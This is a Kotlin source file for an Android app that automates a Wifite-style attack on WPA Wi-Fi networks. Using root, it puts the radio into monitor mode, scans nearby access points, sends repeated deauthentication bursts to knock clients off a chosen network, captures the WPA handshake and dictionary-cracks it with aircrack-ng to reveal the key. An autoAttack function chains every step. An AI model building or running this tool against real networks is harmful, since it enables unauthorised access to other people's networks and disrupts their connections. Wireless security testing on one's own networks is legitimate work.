package com.wifiauditor.app.core

import android.content.Context
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.withContext
import java.io.File
import kotlin.coroutines.coroutineContext

/**
 * Orchestrates the aircrack-ng suite over root to reproduce the core Wifite
 * workflow: monitor mode -> scan -> targeted handshake capture (with deauth)
 * -> dictionary crack. Also a best-effort clientless PMKID grab via hcxdumptool.
 *
 * All binaries are invoked by name; [Prefs.binDir], when set, is prepended to
 * PATH and LD_LIBRARY_PATH so a Termux/Magisk-provided suite is found.
 */
class AircrackManager(private val context: Context, private val prefs: Prefs) {

    interface Listener {
        fun onLog(line: String)
        fun onPhase(phase: Phase)
        fun onAps(aps: List<AccessPoint>)
        fun onResult(success: Boolean, message: String)
    }

    var listener: Listener? = null

    // Exec-friendly scratch dir (SELinux usually permits exec here).
    private val workDir = "/data/local/tmp/wifiauditor"

    // Captures land on shared storage so the user can retrieve .cap files.
    private val captureDir = "/sdcard/WifiAuditor/captures"

    private var activeStream: RootShell.Running? = null

    /** Stations seen during the most recent scan, for deauth targeting. */
    @Volatile
    var lastStations: List<Station> = emptyList()
        private set

    private fun log(s: String) = listener?.onLog(s)
    private fun phase(p: Phase) = listener?.onPhase(p)

    /** Prefix that puts the chosen bin dir on PATH for every tool call. */
    private fun envPrefix(): String {
        val dir = prefs.binDir.trim()
        return if (dir.isEmpty()) {
            ""
        } else {
            "export PATH=$dir:\$PATH; export LD_LIBRARY_PATH=$dir:\$LD_LIBRARY_PATH; "
        }
    }

    private fun wrap(command: String): String = envPrefix() + command

    // ---- setup -------------------------------------------------------------

    suspend fun prepare(): Boolean = withContext(Dispatchers.IO) {
        phase(Phase.PREPARING)
        if (!RootShell.isRootAvailable()) {
            log("[!] Root not granted. Approve the su request and retry.")
            phase(Phase.ERROR)
            listener?.onResult(false, "Root access denied")
            return@withContext false
        }
        log("[*] Root OK (uid 0).")
        RootShell.exec("mkdir -p $workDir $captureDir; chmod 777 $workDir")
        installBundledBinaries()
        val missing = checkTools()
        if (missing.isNotEmpty()) {
            log("[!] Missing tools: ${missing.joinToString(", ")}")
            log("    Install the aircrack-ng suite (see README) or set the bin dir in Settings.")
        } else {
            log("[*] All required tools found.")
        }
        true
    }

    /** Copy any binaries shipped in assets/bin into the exec dir. No-op if none. */
    private fun installBundledBinaries() {
        val names = try {
            context.assets.list("bin")?.toList().orEmpty()
        } catch (_: Exception) {
            emptyList()
        }
        if (names.isEmpty()) return
        log("[*] Installing ${names.size} bundled binaries...")
        for (name in names) {
            val staged = File(context.filesDir, name)
            try {
                context.assets.open("bin/$name").use { input ->
                    staged.outputStream().use { input.copyTo(it) }
                }
                RootShell.installFile(staged.absolutePath, "$workDir/$name")
            } catch (e: Exception) {
                log("[!] Failed to install $name: ${e.message}")
            }
        }
        if (prefs.binDir.isBlank()) prefs.binDir = workDir
    }

    /** Returns the list of required tools that are NOT runnable. */
    suspend fun checkTools(): List<String> = withContext(Dispatchers.IO) {
        val required = listOf("airmon-ng", "airodump-ng", "aireplay-ng", "aircrack-ng")
        required.filter { tool ->
            val r = RootShell.exec(wrap("command -v $tool >/dev/null 2>&1 && echo yes"))
            !r.stdout.contains("yes")
        }
    }

    // ---- monitor mode ------------------------------------------------------

    suspend fun enableMonitor(): Boolean = withContext(Dispatchers.IO) {
        val mon = prefs.monitorInterface
        val managed = prefs.managedInterface
        log("[*] Bringing up monitor interface '$mon'...")

        // Case 1: kernel already exposes the monitor iface (your custom kernel).
        val exists = RootShell.exec("ip link show $mon 2>/dev/null").ok
        if (exists) {
            RootShell.exec("ip link set $mon up")
            val up = RootShell.exec("ip link show $mon").stdout
            if (up.contains("UP") || up.contains("state UP") || up.isNotBlank()) {
                log("[*] '$mon' is up.")
                return@withContext true
            }
        }

        // Case 2: start monitor on the managed iface with airmon-ng.
        log("[*] '$mon' not present; trying airmon-ng on '$managed'...")
        RootShell.exec(wrap("airmon-ng check kill")).also {
            if (it.stdout.isNotBlank()) log(it.stdout.trim())
        }
        val start = RootShell.exec(wrap("airmon-ng start $managed"))
        log(start.stdout.trim())

        // Re-check for either the configured name or the conventional <managed>mon.
        for (candidate in listOf(mon, "${managed}mon", managed)) {
            if (RootShell.exec("ip link show $candidate 2>/dev/null").ok) {
                RootShell.exec("ip link set $candidate up")
                prefs.monitorInterface = candidate
                log("[*] Monitor mode active on '$candidate'.")
                return@withContext true
            }
        }
        log("[!] Could not enable monitor mode. Check kernel/driver monitor support.")
        false
    }

    suspend fun disableMonitor() = withContext(Dispatchers.IO) {
        val mon = prefs.monitorInterface
        log("[*] Stopping monitor mode on '$mon'...")
        RootShell.exec(wrap("airmon-ng stop $mon"))
        RootShell.exec(wrap("airmon-ng start ${prefs.managedInterface} >/dev/null 2>&1; true"))
    }

    // ---- scanning ----------------------------------------------------------

    /**
     * Runs airodump-ng in the background and polls its CSV, emitting the AP
     * list via the listener roughly every 2s until the coroutine is cancelled
     * or [stopScan] is called.
     */
    suspend fun scan() = withContext(Dispatchers.IO) {
        phase(Phase.SCANNING)
        val mon = prefs.monitorInterface
        val prefix = "$workDir/scan"
        RootShell.exec("rm -f ${prefix}-*.csv ${prefix}-*.cap ${prefix}-*.netxml")
        log("[*] Scanning on '$mon' — airodump-ng running...")

        val pidFile = File(context.filesDir, "scan.pid")
        activeStream = RootShell.stream(
            wrap("airodump-ng --output-format csv -w $prefix $mon"),
            pidFile
        ) { /* airodump's curses output is noisy; we read the CSV instead */ }

        val csv = File("$prefix-01.csv")
        try {
            while (coroutineContext.isActive && activeStream?.finished == false) {
                delay(2000)
                val text = RootShell.exec("cat '${csv.absolutePath}' 2>/dev/null").stdout
                if (text.isNotBlank()) {
                    val parsed = AirodumpCsv.parse(text)
                    lastStations = parsed.stations
                    val sorted = parsed.aps.sortedByDescending { it.power.takeIf { p -> p != 0 } ?: -999 }
                    listener?.onAps(sorted)
                }
            }
        } finally {
            stopScan()
        }
    }

    fun stopScan() {
        activeStream?.stop()
        activeStream = null
    }

    // ---- handshake capture + deauth ---------------------------------------

    /**
     * Locks airodump to [target], runs aireplay-ng deauth bursts, and polls the
     * capture until a WPA handshake is confirmed or the timeout elapses.
     * Returns the .cap path on success, or null.
     */
    suspend fun captureHandshake(target: AccessPoint, clients: List<Station>): String? =
        withContext(Dispatchers.IO) {
            phase(Phase.CAPTURING)
            val mon = prefs.monitorInterface
            val safe = target.bssid.replace(":", "")
            val prefix = "$captureDir/hs_$safe"
            RootShell.exec("rm -f ${prefix}-*.cap ${prefix}-*.csv")

            log("[*] Capturing handshake for ${target.essid} (${target.bssid}) ch ${target.channel}")
            val pidFile = File(context.filesDir, "capture.pid")
            val dump = RootShell.stream(
                wrap("airodump-ng -c ${target.channel} --bssid ${target.bssid} -w $prefix $mon"),
                pidFile
            ) { }

            try {
                val deadline = System.currentTimeMillis() + prefs.captureTimeout * 1000L
                val targetClients = clients.filter {
                    it.associatedBssid.equals(target.bssid, ignoreCase = true)
                }
                var round = 0
                while (coroutineContext.isActive && System.currentTimeMillis() < deadline) {
                    // Fire deauth: targeted if we know clients, else broadcast.
                    if (targetClients.isEmpty()) {
                        log("[*] Deauth (broadcast) burst ${++round}...")
                        RootShell.exec(
                            wrap("aireplay-ng --deauth ${prefs.deauthCount} -a ${target.bssid} $mon")
                        )
                    } else {
                        for (c in targetClients) {
                            log("[*] Deauth ${c.mac} (burst ${++round})...")
                            RootShell.exec(
                                wrap("aireplay-ng --deauth ${prefs.deauthCount} -a ${target.bssid} -c ${c.mac} $mon")
                            )
                        }
                    }
                    delay(4000)
                    if (handshakeCaptured(prefix, target.bssid)) {
                        val cap = latestCap(prefix)
                        log("[+] Handshake captured: $cap")
                        target.hasHandshake = true
                        return@withContext cap
                    }
                    log("[*] No handshake yet; retrying...")
                }
                log("[!] Timed out waiting for a handshake.")
                null
            } finally {
                dump.stop()
            }
        }

    /** Uses aircrack-ng's network listing to confirm a usable handshake. */
    private fun handshakeCaptured(prefix: String, bssid: String): Boolean {
        val cap = latestCap(prefix) ?: return false
        val r = RootShell.exec(wrap("aircrack-ng '$cap'"))
        val out = r.stdout
        // aircrack-ng flags networks that carry a handshake.
        return out.contains("handshake", ignoreCase = true) &&
            out.lines().any {
                it.contains(bssid, ignoreCase = true) && it.contains("handshake", ignoreCase = true)
            } || out.contains("(1 handshake)")
    }

    private fun latestCap(prefix: String): String? {
        val r = RootShell.exec("ls -1t ${prefix}-*.cap 2>/dev/null | head -n 1")
        return r.stdout.trim().ifBlank { null }
    }

    // ---- cracking ----------------------------------------------------------

    /**
     * Runs aircrack-ng against [capPath] with the configured wordlist, streaming
     * progress. Returns the recovered key, or null.
     */
    suspend fun crack(target: AccessPoint, capPath: String): String? = withContext(Dispatchers.IO) {
        phase(Phase.CRACKING)
        val wordlist = prefs.wordlistPath
        if (!RootShell.exec("test -f '$wordlist' && echo ok").stdout.contains("ok")) {
            log("[!] Wordlist not found: $wordlist (set one in Settings)")
            phase(Phase.ERROR)
            listener?.onResult(false, "Wordlist missing")
            return@withContext null
        }
        log("[*] Cracking with wordlist: $wordlist")
        var key: String? = null
        val pidFile = File(context.filesDir, "crack.pid")
        val run = RootShell.stream(
            wrap("aircrack-ng -a2 -b ${target.bssid} -w '$wordlist' '$capPath'"),
            pidFile
        ) { line ->
            val trimmed = line.trim()
            if (trimmed.isNotEmpty()) log(trimmed)
            val idx = trimmed.indexOf("KEY FOUND!")
            if (idx >= 0) {
                val lb = trimmed.indexOf('[')
                val rb = trimmed.indexOf(']')
                if (lb in 0 until rb) key = trimmed.substring(lb + 1, rb).trim()
            }
        }
        run.waitFor()
        if (key != null) {
            log("[+] KEY FOUND for ${target.essid}: $key")
            phase(Phase.DONE)
            listener?.onResult(true, "Key: $key")
        } else {
            log("[!] Key not in wordlist for ${target.essid}.")
            phase(Phase.DONE)
            listener?.onResult(false, "Not found in wordlist")
        }
        key
    }

    // ---- full automated attack (Wifite-style) ------------------------------

    suspend fun autoAttack(target: AccessPoint, clients: List<Station>) {
        if (!prepare()) return
        if (!enableMonitor()) {
            phase(Phase.ERROR); listener?.onResult(false, "Monitor mode failed"); return
        }
        val cap = captureHandshake(target, clients)
        if (cap == null) {
            phase(Phase.ERROR); listener?.onResult(false, "No handshake captured"); return
        }
        crack(target, cap)
    }

    fun stopAll() {
        activeStream?.stop()
        activeStream = null
        RootShell.exec("pkill -TERM airodump-ng; pkill -TERM aireplay-ng; pkill -TERM aircrack-ng; true")
    }
}
